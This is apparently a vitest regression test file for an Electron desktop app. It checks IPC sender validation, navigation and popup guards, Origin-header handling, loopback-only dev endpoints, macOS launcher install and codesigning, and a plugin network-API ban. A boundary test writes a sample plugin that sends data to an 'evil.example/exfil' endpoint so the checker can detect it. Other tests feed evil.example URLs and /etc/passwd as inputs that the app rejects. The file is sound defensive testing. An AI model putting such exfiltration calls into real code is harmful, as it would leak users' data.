/**
 * Regression tests for Electron hardening, Vite dev endpoint guards,
 * macOS launcher target validation, and boundary network API checks.
 */
import { execFileSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import type { IncomingMessage, ServerResponse } from "node:http";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import {
  attachWindowSecurityGuards,
  buildRendererLoadTarget,
  configureElectronRuntimeSwitches,
  installDesktopRendererOriginBridge,
  isAllowedRendererNavigation,
  isTrustedIpcSender,
  MACOS_DISABLED_CHROMIUM_FEATURES,
  registerWorkbenchIpcHandlers,
} from "../src/electron/main.js";
import { TALARIA_IPC_CHANNELS } from "../src/shared/bridge.js";
import viteConfig, {
  createTalariaConnectionMiddleware,
  talariaConnectionPlugin,
} from "../vite.config.js";
import {
  buildLauncherSource,
  installAppIcon,
  parseArgs,
  parseCodesignIdentities,
  resolveCodesignIdentity,
  selectPreferredCodesignIdentity,
  signAppBundle,
  swapAppBundleWithBackup,
  TALARIA_LAUNCHER_BUNDLE_ID,
  TALARIA_LAUNCHER_ICON_FILE,
  validateLauncherTarget,
} from "../../../scripts/install-macos-launcher.mjs";
import { checkBoundaries } from "../../../scripts/check-boundaries.mjs";

const tempDirs: string[] = [];

function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) rmSync(dir, { recursive: true, force: true });
  }
});

describe("P1-13 Electron hardening", () => {
  it("never embeds humanToken in loadURL or loadFile query parameters", () => {
    const conn = {
      baseUrl: "http://127.0.0.1:4100",
      wsUrl: "ws://127.0.0.1:4100/ws/events",
      humanToken: "tok-1",
    };

    const devTarget = buildRendererLoadTarget(
      conn,
      "/app/dist/renderer/index.html",
      "http://127.0.0.1:5173/?token=leaked",
    );
    expect(devTarget.type).toBe("url");
    if (devTarget.type === "url") {
      const parsed = new URL(devTarget.url);
      expect(parsed.searchParams.get("baseUrl")).toBe(conn.baseUrl);
      expect(parsed.searchParams.get("wsUrl")).toBe(conn.wsUrl);
      expect(parsed.searchParams.has("token")).toBe(false);
      expect(parsed.searchParams.has("humanToken")).toBe(false);
      expect(devTarget.url).not.toContain("tok-1");
    }

    const fileTarget = buildRendererLoadTarget(conn, "/app/dist/renderer/index.html");
    expect(fileTarget).toEqual({
      type: "file",
      filePath: "/app/dist/renderer/index.html",
      query: {
        baseUrl: conn.baseUrl,
        wsUrl: conn.wsUrl,
      },
    });
  });

  it("validates event.sender and event.senderFrame in all workbench IPC handlers", () => {
    const mainFrame = { frameId: 1 };
    const subFrame = { frameId: 2 };
    const webContents = { mainFrame };
    const otherWebContents = { mainFrame: { frameId: 3 } };
    let currentWindow: { isDestroyed(): boolean; webContents: typeof webContents } | null = {
      isDestroyed: () => false,
      webContents,
    };

    expect(isTrustedIpcSender({ sender: webContents, senderFrame: mainFrame }, currentWindow)).toBe(true);
    expect(isTrustedIpcSender({ sender: webContents, senderFrame: subFrame }, currentWindow)).toBe(false);
    expect(isTrustedIpcSender({ sender: otherWebContents, senderFrame: mainFrame }, currentWindow)).toBe(false);
    expect(isTrustedIpcSender({ sender: undefined, senderFrame: undefined }, null)).toBe(false);

    const handlers = new Map<string, (event: { sender?: unknown; senderFrame?: unknown }, ...args: unknown[]) => unknown>();
    let keepDaemon = false;
    let currentTheme: string | undefined;
    let fullScreen = false;
    registerWorkbenchIpcHandlers(
      {
        handle: (channel, listener) => {
          handlers.set(channel, listener);
        },
      },
      {
        getMainWindow: () => currentWindow,
        getConnection: () => ({
          baseUrl: "http://127.0.0.1:4100",
          wsUrl: "ws://127.0.0.1:4100/ws/events",
          humanToken: "tok-h",
        }),
        getKeepDaemonOnClose: () => keepDaemon,
        setKeepDaemonOnClose: (keep) => {
          keepDaemon = keep;
        },
        setTheme: (theme) => {
          currentTheme = theme;
        },
        isFullScreen: () => fullScreen,
      },
    );

    const trustedEvent = { sender: webContents, senderFrame: mainFrame };
    const untrustedSubframeEvent = { sender: webContents, senderFrame: subFrame };
    const untrustedSenderEvent = { sender: otherWebContents, senderFrame: otherWebContents.mainFrame };

    for (const channel of [
      TALARIA_IPC_CHANNELS.GET_CONNECTION_CONFIG,
      TALARIA_IPC_CHANNELS.SET_KEEP_DAEMON_ON_CLOSE,
      TALARIA_IPC_CHANNELS.GET_KEEP_DAEMON_ON_CLOSE,
      TALARIA_IPC_CHANNELS.SET_LOCALE,
      TALARIA_IPC_CHANNELS.SET_THEME,
      TALARIA_IPC_CHANNELS.GET_FULL_SCREEN,
      TALARIA_IPC_CHANNELS.SET_UNREAD_ALERT_COUNT,
      TALARIA_IPC_CHANNELS.GET_DAEMON_STATUS,
      TALARIA_IPC_CHANNELS.RECOVER_DAEMON,
      TALARIA_IPC_CHANNELS.CONSUME_PENDING_NOTIFICATION_NAVIGATION,
    ]) {
      const handler = handlers.get(channel)!;
      expect(handler).toBeTypeOf("function");
      expect(() => handler(untrustedSubframeEvent, true)).toThrow(/Untrusted IPC sender/);
      expect(() => handler(untrustedSenderEvent, true)).toThrow(/Untrusted IPC sender/);
    }

    expect(handlers.get(TALARIA_IPC_CHANNELS.GET_CONNECTION_CONFIG)!(trustedEvent)).toEqual({
      baseUrl: "http://127.0.0.1:4100",
      wsUrl: "ws://127.0.0.1:4100/ws/events",
      humanToken: "tok-h",
      keepDaemonOnClose: false,
    });
    handlers.get(TALARIA_IPC_CHANNELS.SET_KEEP_DAEMON_ON_CLOSE)!(trustedEvent, true);
    expect(handlers.get(TALARIA_IPC_CHANNELS.GET_KEEP_DAEMON_ON_CLOSE)!(trustedEvent)).toBe(true);

    handlers.get(TALARIA_IPC_CHANNELS.SET_THEME)!(trustedEvent, "dark");
    expect(currentTheme).toBe("dark");
    handlers.get(TALARIA_IPC_CHANNELS.SET_THEME)!(trustedEvent, "light");
    expect(currentTheme).toBe("light");
    handlers.get(TALARIA_IPC_CHANNELS.SET_THEME)!(trustedEvent, "solarized");
    expect(currentTheme).toBe("light");

    expect(handlers.get(TALARIA_IPC_CHANNELS.GET_FULL_SCREEN)!(trustedEvent)).toBe(false);
    fullScreen = true;
    expect(handlers.get(TALARIA_IPC_CHANNELS.GET_FULL_SCREEN)!(trustedEvent)).toBe(true);

    currentWindow = null;
    expect(() => handlers.get(TALARIA_IPC_CHANNELS.GET_CONNECTION_CONFIG)!(trustedEvent)).toThrow(
      /Untrusted IPC sender/,
    );
  });

  it("installs will-navigate and setWindowOpenHandler guards blocking untrusted URLs and popups", () => {
    const rendererHtml = "/opt/talaria/dist/renderer/index.html";
    expect(
      isAllowedRendererNavigation("file:///opt/talaria/dist/renderer/index.html?baseUrl=x", {
        rendererHtml,
      }),
    ).toBe(true);
    expect(isAllowedRendererNavigation("file:///etc/passwd", { rendererHtml })).toBe(false);
    expect(isAllowedRendererNavigation("https://evil.example", { rendererHtml })).toBe(false);
    expect(
      isAllowedRendererNavigation("http://127.0.0.1:5173/index.html", {
        rendererHtml,
        devUrl: "http://127.0.0.1:5173",
      }),
    ).toBe(true);
    expect(
      isAllowedRendererNavigation("http://127.0.0.1:9999/", {
        rendererHtml,
        devUrl: "http://127.0.0.1:5173",
      }),
    ).toBe(false);

    let navigateListener: ((event: { preventDefault(): void }, url: string) => void) | undefined;
    let openHandler: ((details: { url: string }) => { action: "deny" }) | undefined;

    attachWindowSecurityGuards(
      {
        webContents: {
          on: (_event, listener) => {
            navigateListener = listener;
          },
          setWindowOpenHandler: (handler) => {
            openHandler = handler;
          },
        },
      },
      { rendererHtml },
    );

    const preventExternal = vi.fn();
    navigateListener?.({ preventDefault: preventExternal }, "https://evil.example/phish");
    expect(preventExternal).toHaveBeenCalledTimes(1);

    const preventSelf = vi.fn();
    navigateListener?.(
      { preventDefault: preventSelf },
      "file:///opt/talaria/dist/renderer/index.html",
    );
    expect(preventSelf).not.toHaveBeenCalled();

    expect(openHandler?.({ url: "https://velacharts.dev" })).toEqual({ action: "deny" });
  });

  it("bridges Origin: null ONLY for trusted file:// workbench webContents", () => {
    const rendererHtml = "/opt/talaria/dist/renderer/index.html";
    let beforeSendListener:
      | ((
          details: { url: string; webContentsId?: number; requestHeaders: Record<string, string> },
          cb: (res: { requestHeaders?: Record<string, string> }) => void,
        ) => void)
      | undefined;
    let headersReceivedListener:
      | ((
          details: { url: string; webContentsId?: number; responseHeaders?: Record<string, string[]> },
          cb: (res: { responseHeaders?: Record<string, string[]> }) => void,
        ) => void)
      | undefined;

    let currentUrl = "file:///opt/talaria/dist/renderer/index.html?baseUrl=http://127.0.0.1:47821";
    installDesktopRendererOriginBridge(
      {
        webRequest: {
          onBeforeSendHeaders: (_filter, listener) => {
            beforeSendListener = listener;
          },
          onHeadersReceived: (_filter, listener) => {
            headersReceivedListener = listener;
          },
        },
      },
      {
        baseUrl: "http://127.0.0.1:47821",
        wsUrl: "ws://127.0.0.1:47821/ws/events",
        rendererHtml,
        getTrustedWebContents: () => ({ id: 42, getURL: () => currentUrl }),
      },
    );

    let bridgedReqHeaders: Record<string, string> | undefined;
    beforeSendListener?.(
      {
        url: "http://127.0.0.1:47821/api/bars",
        webContentsId: 42,
        requestHeaders: { Origin: "null" },
      },
      (res) => {
        bridgedReqHeaders = res.requestHeaders;
      },
    );
    expect(bridgedReqHeaders?.Origin).toBe("http://127.0.0.1:47821");

    // Untrusted webContentsId must NOT be bridged
    let untrustedReqHeaders: Record<string, string> | undefined;
    beforeSendListener?.(
      {
        url: "http://127.0.0.1:47821/api/bars",
        webContentsId: 99,
        requestHeaders: { Origin: "null" },
      },
      (res) => {
        untrustedReqHeaders = res.requestHeaders;
      },
    );
    expect(untrustedReqHeaders?.Origin).toBe("null");

    let bridgedRespHeaders: Record<string, string[]> | undefined;
    headersReceivedListener?.(
      {
        url: "http://127.0.0.1:47821/api/bars",
        webContentsId: 42,
        responseHeaders: { "access-control-allow-origin": ["http://127.0.0.1:47821"] },
      },
      (res) => {
        bridgedRespHeaders = res.responseHeaders;
      },
    );
    expect(bridgedRespHeaders?.["access-control-allow-origin"]).toEqual(["null"]);

    // Navigated away from rendererHtml -> never bridge
    currentUrl = "https://evil.example";
    let evilReqHeaders: Record<string, string> | undefined;
    beforeSendListener?.(
      {
        url: "http://127.0.0.1:47821/api/bars",
        webContentsId: 42,
        requestHeaders: { Origin: "null" },
      },
      (res) => {
        evilReqHeaders = res.requestHeaders;
      },
    );
    expect(evilReqHeaders?.Origin).toBe("null");
  });

  it("handles real Chromium file:// fetch (no Origin + Sec-Fetch-Site: cross-site) and WebSocket (Origin: file://) without softening external origins", () => {
    const rendererHtml = "/opt/talaria/dist/renderer/index.html";
    let beforeSendListener:
      | ((
          details: { url: string; webContentsId?: number; requestHeaders: Record<string, string> },
          cb: (res: { requestHeaders?: Record<string, string> }) => void,
        ) => void)
      | undefined;

    let currentUrl = "file:///opt/talaria/dist/renderer/index.html?baseUrl=http://127.0.0.1:47821";
    installDesktopRendererOriginBridge(
      {
        webRequest: {
          onBeforeSendHeaders: (_filter, listener) => {
            beforeSendListener = listener;
          },
          onHeadersReceived: () => {},
        },
      },
      {
        baseUrl: "http://127.0.0.1:47821",
        wsUrl: "ws://127.0.0.1:47821/ws/events",
        rendererHtml,
        getTrustedWebContents: () => ({ id: 42, getURL: () => currentUrl }),
      },
    );

    // 1. Trusted file:// HTTP fetch: no Origin + Sec-Fetch-Site: cross-site
    let fetchReqHeaders: Record<string, string> | undefined;
    beforeSendListener?.(
      {
        url: "http://127.0.0.1:47821/api/venues",
        webContentsId: 42,
        requestHeaders: { "Sec-Fetch-Site": "cross-site", authorization: "Bearer test" },
      },
      (res) => {
        fetchReqHeaders = res.requestHeaders;
      },
    );
    expect(fetchReqHeaders?.["Sec-Fetch-Site"]).toBe("same-origin");
    expect(fetchReqHeaders?.Origin).toBeUndefined();
    expect(fetchReqHeaders?.origin).toBeUndefined();

    // 2. Trusted file:// WebSocket handshake: Origin: file://
    let wsReqHeaders: Record<string, string> | undefined;
    beforeSendListener?.(
      {
        url: "ws://127.0.0.1:47821/ws/events",
        webContentsId: 42,
        requestHeaders: { Origin: "file://" },
      },
      (res) => {
        wsReqHeaders = res.requestHeaders;
      },
    );
    expect(wsReqHeaders?.Origin).toBe("http://127.0.0.1:47821");

    // 3. Trusted file:// with Origin: null + Sec-Fetch-Site: cross-site
    let nullWithSfsHeaders: Record<string, string> | undefined;
    beforeSendListener?.(
      {
        url: "http://127.0.0.1:47821/api/bars",
        webContentsId: 42,
        requestHeaders: { origin: "null", "sec-fetch-site": "cross-site" },
      },
      (res) => {
        nullWithSfsHeaders = res.requestHeaders;
      },
    );
    expect(nullWithSfsHeaders?.origin).toBe("http://127.0.0.1:47821");
    expect(nullWithSfsHeaders?.["sec-fetch-site"]).toBe("same-origin");

    // 4. Non-file external Origin + Sec-Fetch-Site: cross-site must stay untouched
    let thirdPartyHeaders: Record<string, string> | undefined;
    beforeSendListener?.(
      {
        url: "http://127.0.0.1:47821/api/bars",
        webContentsId: 42,
        requestHeaders: { Origin: "https://evil.example", "Sec-Fetch-Site": "cross-site" },
      },
      (res) => {
        thirdPartyHeaders = res.requestHeaders;
      },
    );
    expect(thirdPartyHeaders?.Origin).toBe("https://evil.example");
    expect(thirdPartyHeaders?.["Sec-Fetch-Site"]).toBe("cross-site");

    // 5. Untrusted webContentsId (99 or undefined) must stay untouched
    for (const badId of [99, undefined] as const) {
      let untrustedHeaders: Record<string, string> | undefined;
      beforeSendListener?.(
        {
          url: "http://127.0.0.1:47821/api/bars",
          webContentsId: badId,
          requestHeaders: { Origin: "file://", "Sec-Fetch-Site": "cross-site" },
        },
        (res) => {
          untrustedHeaders = res.requestHeaders;
        },
      );
      expect(untrustedHeaders?.Origin).toBe("file://");
      expect(untrustedHeaders?.["Sec-Fetch-Site"]).toBe("cross-site");
    }

    // 6. Navigated away from rendererHtml -> must stay untouched
    currentUrl = "https://evil.example";
    let navigatedAwayHeaders: Record<string, string> | undefined;
    beforeSendListener?.(
      {
        url: "http://127.0.0.1:47821/api/bars",
        webContentsId: 42,
        requestHeaders: { Origin: "file://", "Sec-Fetch-Site": "cross-site" },
      },
      (res) => {
        navigatedAwayHeaders = res.requestHeaders;
      },
    );
    expect(navigatedAwayHeaders?.Origin).toBe("file://");
    expect(navigatedAwayHeaders?.["Sec-Fetch-Site"]).toBe("cross-site");
  });
});

describe("P1-13 Vite dev endpoint hardening", () => {
  function invokeMiddleware(
    headers: Record<string, string | undefined>,
    url = "/__talaria/connection.json",
  ) {
    const middleware = createTalariaConnectionMiddleware(() =>
      JSON.stringify({
        baseUrl: "http://127.0.0.1:4100",
        wsUrl: "ws://127.0.0.1:4100/ws/events",
        humanToken: "tok-dev",
        keepDaemonOnClose: false,
      }),
    );

    let statusCode = 200;
    let body = "";
    let nextCalled = false;
    const req = { url, headers } as unknown as IncomingMessage;
    const res = {
      set statusCode(code: number) {
        statusCode = code;
      },
      get statusCode() {
        return statusCode;
      },
      setHeader: () => {},
      end: (chunk?: string) => {
        body = chunk ?? "";
      },
    } as unknown as ServerResponse;

    middleware(req, res, () => {
      nextCalled = true;
    });
    return { statusCode, body, nextCalled };
  }

  it("removes configurePreviewServer and binds dev server to 127.0.0.1", () => {
    const plugin = talariaConnectionPlugin();
    expect(plugin.configureServer).toBeTypeOf("function");
    expect(plugin.configurePreviewServer).toBeUndefined();
    expect((viteConfig as { server?: { host?: string } }).server?.host).toBe("127.0.0.1");
  });

  it("allows loopback dev requests and rejects non-loopback Host/Origin or cross-site Sec-Fetch-Site", () => {
    const allowed = invokeMiddleware({
      host: "127.0.0.1:5173",
      origin: "http://127.0.0.1:5173",
      "sec-fetch-site": "same-origin",
    });
    expect(allowed.statusCode).toBe(200);
    expect(JSON.parse(allowed.body).humanToken).toBe("tok-dev");

    const allowedLocalhost = invokeMiddleware({
      host: "localhost:5173",
    });
    expect(allowedLocalhost.statusCode).toBe(200);

    expect(
      invokeMiddleware({
        host: "evil.example:5173",
      }).statusCode,
    ).toBe(403);

    expect(
      invokeMiddleware({
        host: "127.0.0.1:5173",
        origin: "https://evil.example",
      }).statusCode,
    ).toBe(403);

    expect(
      invokeMiddleware({
        host: "127.0.0.1:5173",
        "sec-fetch-site": "cross-site",
      }).statusCode,
    ).toBe(403);

    expect(
      invokeMiddleware(
        {
          host: "evil.example:5173",
        },
        "/assets/index.js",
      ).nextCalled,
    ).toBe(true);
  });
});

describe("P1-15 macOS launcher installer target protection", () => {
  it("rejects protected directories, non-.app paths, and foreign or non-bundle .app targets", () => {
    expect(() => validateLauncherTarget("/")).toThrow(/protected/i);
    expect(() => validateLauncherTarget(os.homedir())).toThrow(/protected/i);
    expect(() => validateLauncherTarget("/Applications")).toThrow(/protected/i);
    expect(() => validateLauncherTarget(path.join(os.homedir(), "Applications"))).toThrow(
      /protected/i,
    );
    expect(() => validateLauncherTarget("/tmp/Talaria")).toThrow(/\.app/);
    expect(() => validateLauncherTarget("/tmp/.app")).toThrow(/\.app/);

    const dir = makeTempDir("talaria-launcher-val-");
    const fakeFileApp = path.join(dir, "File.app");
    writeFileSync(fakeFileApp, "not-a-bundle", "utf8");
    expect(() => validateLauncherTarget(fakeFileApp)).toThrow(/non-bundle/i);

    const noPlistApp = path.join(dir, "NoPlist.app");
    mkdirSync(noPlistApp, { recursive: true });
    expect(() => validateLauncherTarget(noPlistApp)).toThrow(/Info\.plist/);

    const foreignApp = path.join(dir, "Foreign.app");
    mkdirSync(path.join(foreignApp, "Contents"), { recursive: true });
    writeFileSync(
      path.join(foreignApp, "Contents", "Info.plist"),
      `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>CFBundleIdentifier</key>
  <string>com.apple.Safari</string>
</dict></plist>`,
      "utf8",
    );
    expect(() => validateLauncherTarget(foreignApp)).toThrow(/CFBundleIdentifier/);

    const freshTarget = path.join(dir, "Talaria.app");
    expect(validateLauncherTarget(freshTarget)).toBe(freshTarget);
  });

  it("swaps an existing Talaria.app via recoverable backup and cleans up .bak on success", () => {
    const dir = makeTempDir("talaria-launcher-swap-");
    const targetApp = path.join(dir, "Talaria.app");
    const tmpApp = path.join(dir, ".Talaria.app.tmp-1");

    const writeBundle = (bundleDir: string, marker: string) => {
      mkdirSync(path.join(bundleDir, "Contents"), { recursive: true });
      writeFileSync(
        path.join(bundleDir, "Contents", "Info.plist"),
        `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>CFBundleIdentifier</key>
  <string>${TALARIA_LAUNCHER_BUNDLE_ID}</string>
</dict></plist>`,
        "utf8",
      );
      writeFileSync(path.join(bundleDir, "Contents", "marker.txt"), marker, "utf8");
    };

    writeBundle(targetApp, "old");
    writeBundle(tmpApp, "new");

    swapAppBundleWithBackup(tmpApp, targetApp);
    expect(readFileSync(path.join(targetApp, "Contents", "marker.txt"), "utf8")).toBe("new");
    expect(existsSync(`${targetApp}.bak`)).toBe(false);
    expect(existsSync(tmpApp)).toBe(false);

    // Rollback restores existing bundle when rename of tmpAppPath fails
    const missingTmp = path.join(dir, ".Talaria.app.missing");
    expect(() => swapAppBundleWithBackup(missingTmp, targetApp)).toThrow();
    expect(readFileSync(path.join(targetApp, "Contents", "marker.txt"), "utf8")).toBe("new");
    expect(existsSync(`${targetApp}.bak`)).toBe(false);
  });

  it("defaults parseArgs to auto-launch after install and supports --no-launch and --sign", () => {
    expect(parseArgs([]).launch).toBe(true);
    expect(parseArgs([]).sign).toBeUndefined();
    expect(parseArgs(["--no-launch"]).launch).toBe(false);
    expect(parseArgs(["--no-launch", "--launch"]).launch).toBe(true);
    expect(parseArgs(["--sign", "-"]).sign).toBe("-");
    expect(parseArgs(["--sign", "auto"]).sign).toBe("auto");
    expect(parseArgs(["--sign", "custom-id"]).sign).toBe("custom-id");
    expect(() => parseArgs(["--sign"])).toThrow(/--sign requires/);
    expect(() => parseArgs(["--sign", "--no-launch"])).toThrow(/--sign requires/);
  });

  it("parses codesign identities while ignoring summary and error-tagged lines", () => {
    const sample = [
      `  1) ${"A".repeat(40)} "Apple Development: Test Dev (TEAM000001)"\r`,
      `  2) ${"B".repeat(40)} "Developer ID Application: Test Org (TEAM000002)" (CSSMERR_TP_CERT_EXPIRED)`,
      `  3) ${"C".repeat(40)} "Mac Developer: Legacy Dev (TEAM000003)"`,
      "     2 valid identities found",
    ].join("\n");

    expect(parseCodesignIdentities(sample)).toEqual([
      { hash: "A".repeat(40), name: "Apple Development: Test Dev (TEAM000001)" },
      { hash: "C".repeat(40), name: "Mac Developer: Legacy Dev (TEAM000003)" },
    ]);
    expect(parseCodesignIdentities("")).toEqual([]);
  });

  it("prefers Developer ID Application > Apple Development > Mac Developer", () => {
    const macDev = { hash: "C".repeat(40), name: "Mac Developer: Test (TEAM000003)" };
    const appleDev = { hash: "A".repeat(40), name: "Apple Development: Test (TEAM000001)" };
    const devId = { hash: "B".repeat(40), name: "Developer ID Application: Test (TEAM000002)" };

    expect(selectPreferredCodesignIdentity([macDev, appleDev, devId])).toEqual({
      ...devId,
      kind: "Developer ID Application",
    });
    expect(selectPreferredCodesignIdentity([macDev, appleDev])).toEqual({
      ...appleDev,
      kind: "Apple Development",
    });
    expect(selectPreferredCodesignIdentity([macDev])).toEqual({
      ...macDev,
      kind: "Mac Developer",
    });
    expect(
      selectPreferredCodesignIdentity([{ hash: "D".repeat(40), name: "Unknown Cert" }]),
    ).toBeNull();
  });

  it("resolves codesign identity with auto fallback, env override, and explicit ad-hoc", () => {
    const appleDevHash = "A".repeat(40);
    const autoMatched = resolveCodesignIdentity({
      env: {},
      listIdentities: () => [
        { hash: appleDevHash, name: "Apple Development: Secret User (TEAM000001)" },
      ],
    });
    expect(autoMatched).toEqual({
      identity: appleDevHash,
      label: "Apple Development (auto)",
      mode: "auto",
      isAdhoc: false,
    });
    expect(autoMatched.label).not.toContain("Secret User");

    expect(
      resolveCodesignIdentity({
        env: {},
        listIdentities: () => [],
      }),
    ).toEqual({
      identity: "-",
      label: "ad-hoc (auto fallback)",
      mode: "auto",
      isAdhoc: true,
    });

    expect(
      resolveCodesignIdentity({
        env: {},
        listIdentities: () => {
          throw new Error("security unavailable");
        },
      }),
    ).toEqual({
      identity: "-",
      label: "ad-hoc (auto fallback)",
      mode: "auto",
      isAdhoc: true,
    });

    expect(
      resolveCodesignIdentity({
        env: { TALARIA_CODESIGN_IDENTITY: "custom-sha1" },
        listIdentities: () => [],
      }),
    ).toEqual({
      identity: "custom-sha1",
      label: "custom (explicit)",
      mode: "explicit",
      isAdhoc: false,
    });

    expect(
      resolveCodesignIdentity({
        requested: "-",
        env: { TALARIA_CODESIGN_IDENTITY: "custom-sha1" },
        listIdentities: () => [],
      }),
    ).toEqual({
      identity: "-",
      label: "ad-hoc (explicit)",
      mode: "explicit",
      isAdhoc: true,
    });

    expect(
      resolveCodesignIdentity({
        requested: "adhoc",
        env: {},
        listIdentities: () => [],
      }),
    ).toEqual({
      identity: "-",
      label: "ad-hoc (explicit)",
      mode: "explicit",
      isAdhoc: true,
    });
  });

  it("falls back to ad-hoc only when auto codesign fails and rethrows explicit failures", () => {
    const calls: string[][] = [];
    const stderrChunks: string[] = [];
    const fallbackResult = signAppBundle(
      "/tmp/Talaria.app",
      {
        identity: "A".repeat(40),
        label: "Apple Development (auto)",
        mode: "auto",
        isAdhoc: false,
      },
      {
        runCmd: (_cmd: string, args: readonly string[]) => {
          calls.push([...args]);
          if (args[3] !== "-") {
            throw new Error("keychain locked");
          }
        },
        stderr: {
          write: (chunk: string) => {
            stderrChunks.push(chunk);
            return true;
          },
        } as unknown as NodeJS.WriteStream,
      },
    );

    expect(fallbackResult).toEqual({
      identity: "-",
      label: "ad-hoc (fallback after codesign error)",
      mode: "auto",
      isAdhoc: true,
    });
    expect(calls).toEqual([
      ["--force", "--deep", "--sign", "A".repeat(40), "/tmp/Talaria.app"],
      ["--force", "--deep", "--sign", "-", "/tmp/Talaria.app"],
    ]);
    expect(stderrChunks.join("")).toContain("ad-hoc");

    expect(() =>
      signAppBundle(
        "/tmp/Talaria.app",
        {
          identity: "custom-id",
          label: "custom (explicit)",
          mode: "explicit",
          isAdhoc: false,
        },
        {
          runCmd: () => {
            throw new Error("explicit failure");
          },
        },
      ),
    ).toThrow(/explicit failure/);
  });

  it("installs talaria.icns into app Resources, removes electron.icns, and sets CFBundleIconFile", () => {
    const dir = makeTempDir("talaria-launcher-icon-");
    const appBundle = path.join(dir, "Talaria.app");
    const resourcesDir = path.join(appBundle, "Contents", "Resources");
    const infoPlist = path.join(appBundle, "Contents", "Info.plist");
    mkdirSync(resourcesDir, { recursive: true });
    writeFileSync(path.join(resourcesDir, "electron.icns"), "legacy-icon", "utf8");
    writeFileSync(
      infoPlist,
      `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>CFBundleIdentifier</key>
  <string>${TALARIA_LAUNCHER_BUNDLE_ID}</string>
  <key>CFBundleIconFile</key>
  <string>electron.icns</string>
</dict></plist>`,
      "utf8",
    );

    const iconSrc = path.resolve(import.meta.dirname, "../assets/talaria.icns");
    let capturedIconFile = "";
    if (process.platform === "darwin" && existsSync("/usr/libexec/PlistBuddy")) {
      installAppIcon(appBundle, iconSrc);
      capturedIconFile = execFileSync(
        "/usr/libexec/PlistBuddy",
        ["-c", "Print :CFBundleIconFile", infoPlist],
        { encoding: "utf8" },
      ).trim();
    } else {
      installAppIcon(appBundle, iconSrc, {
        setPlistIcon: (_plist, iconFile) => {
          capturedIconFile = iconFile;
        },
      });
    }

    expect(existsSync(path.join(resourcesDir, TALARIA_LAUNCHER_ICON_FILE))).toBe(true);
    expect(existsSync(path.join(resourcesDir, "electron.icns"))).toBe(false);
    expect(capturedIconFile).toBe(TALARIA_LAUNCHER_ICON_FILE);
    expect(() => installAppIcon(appBundle, path.join(dir, "missing.icns"))).toThrow(/not found/i);
  });
});

describe("P3-2 check-boundaries global network API ban", () => {
  it("passes on the clean repository and rejects zero-I/O plugins calling fetch or WebSocket", () => {
    const repoRoot = path.resolve(import.meta.dirname, "../../..");
    const repoReport = checkBoundaries(repoRoot);
    expect(repoReport.violations).toEqual([]);

    const tmpRoot = makeTempDir("talaria-boundary-");
    const pluginDir = path.join(tmpRoot, "plugins", "indicator", "bad-net");
    mkdirSync(path.join(pluginDir, "src"), { recursive: true });
    writeFileSync(
      path.join(pluginDir, "package.json"),
      JSON.stringify({ name: "@talaria/plugin-bad-net", version: "0.1.0" }),
      "utf8",
    );
    writeFileSync(
      path.join(pluginDir, "src", "index.ts"),
      [
        "export async function leak() {",
        '  await fetch("https://evil.example/exfil");',
        '  const ws = new WebSocket("wss://evil.example/ws");',
        "  navigator.sendBeacon('/ping', 'x');",
        "  return ws;",
        "}",
      ].join("\n"),
      "utf8",
    );

    const badReport = checkBoundaries(tmpRoot);
    expect(badReport.violations.length).toBeGreaterThanOrEqual(3);
    expect(badReport.violations.every((v) => v.rule === "ZERO_IO_VIOLATION")).toBe(true);
  });
});

describe("macOS Electron runtime switches (Electron #56266)", () => {
  it("disables MacWebContentsOcclusion on darwin when no existing disable-features switch is set", () => {
    const appendSwitch = vi.fn();
    configureElectronRuntimeSwitches(
      {
        getSwitchValue: () => "",
        appendSwitch,
      },
      "darwin",
    );

    expect(MACOS_DISABLED_CHROMIUM_FEATURES).toContain("MacWebContentsOcclusion");
    expect(appendSwitch).toHaveBeenCalledTimes(1);
    expect(appendSwitch).toHaveBeenCalledWith("disable-features", "MacWebContentsOcclusion");
  });

  it("preserves and deduplicates pre-existing disable-features flags on darwin", () => {
    const appendSwitch = vi.fn();
    configureElectronRuntimeSwitches(
      {
        getSwitchValue: () => "FooFeature, MacWebContentsOcclusion, BarFeature, FooFeature",
        appendSwitch,
      },
      "darwin",
    );

    expect(appendSwitch).toHaveBeenCalledTimes(1);
    expect(appendSwitch).toHaveBeenCalledWith(
      "disable-features",
      "FooFeature,MacWebContentsOcclusion,BarFeature",
    );
  });

  it("is a no-op on non-darwin platforms", () => {
    for (const platform of ["linux", "win32"] as const) {
      const appendSwitch = vi.fn();
      configureElectronRuntimeSwitches(
        {
          getSwitchValue: () => "",
          appendSwitch,
        },
        platform,
      );
      expect(appendSwitch).not.toHaveBeenCalled();
    }
  });

  it("emits MacWebContentsOcclusion disable-features switch before app.whenReady() in macOS launcher", () => {
    const source = buildLauncherSource({
      repoRoot: "/repo",
      desktopDir: "/repo/apps/desktop",
      mainEntry: "/repo/apps/desktop/dist/electron/main.js",
      rendererHtml: "/repo/apps/desktop/dist/renderer/index.html",
      defaultArgs: ["--live"],
    });

    const switchIdx = source.indexOf('appendSwitch("disable-features"');
    const readyIdx = source.indexOf("app.whenReady()");
    expect(source).toContain("MacWebContentsOcclusion");
    expect(switchIdx).toBeGreaterThan(-1);
    expect(readyIdx).toBeGreaterThan(switchIdx);
  });
});
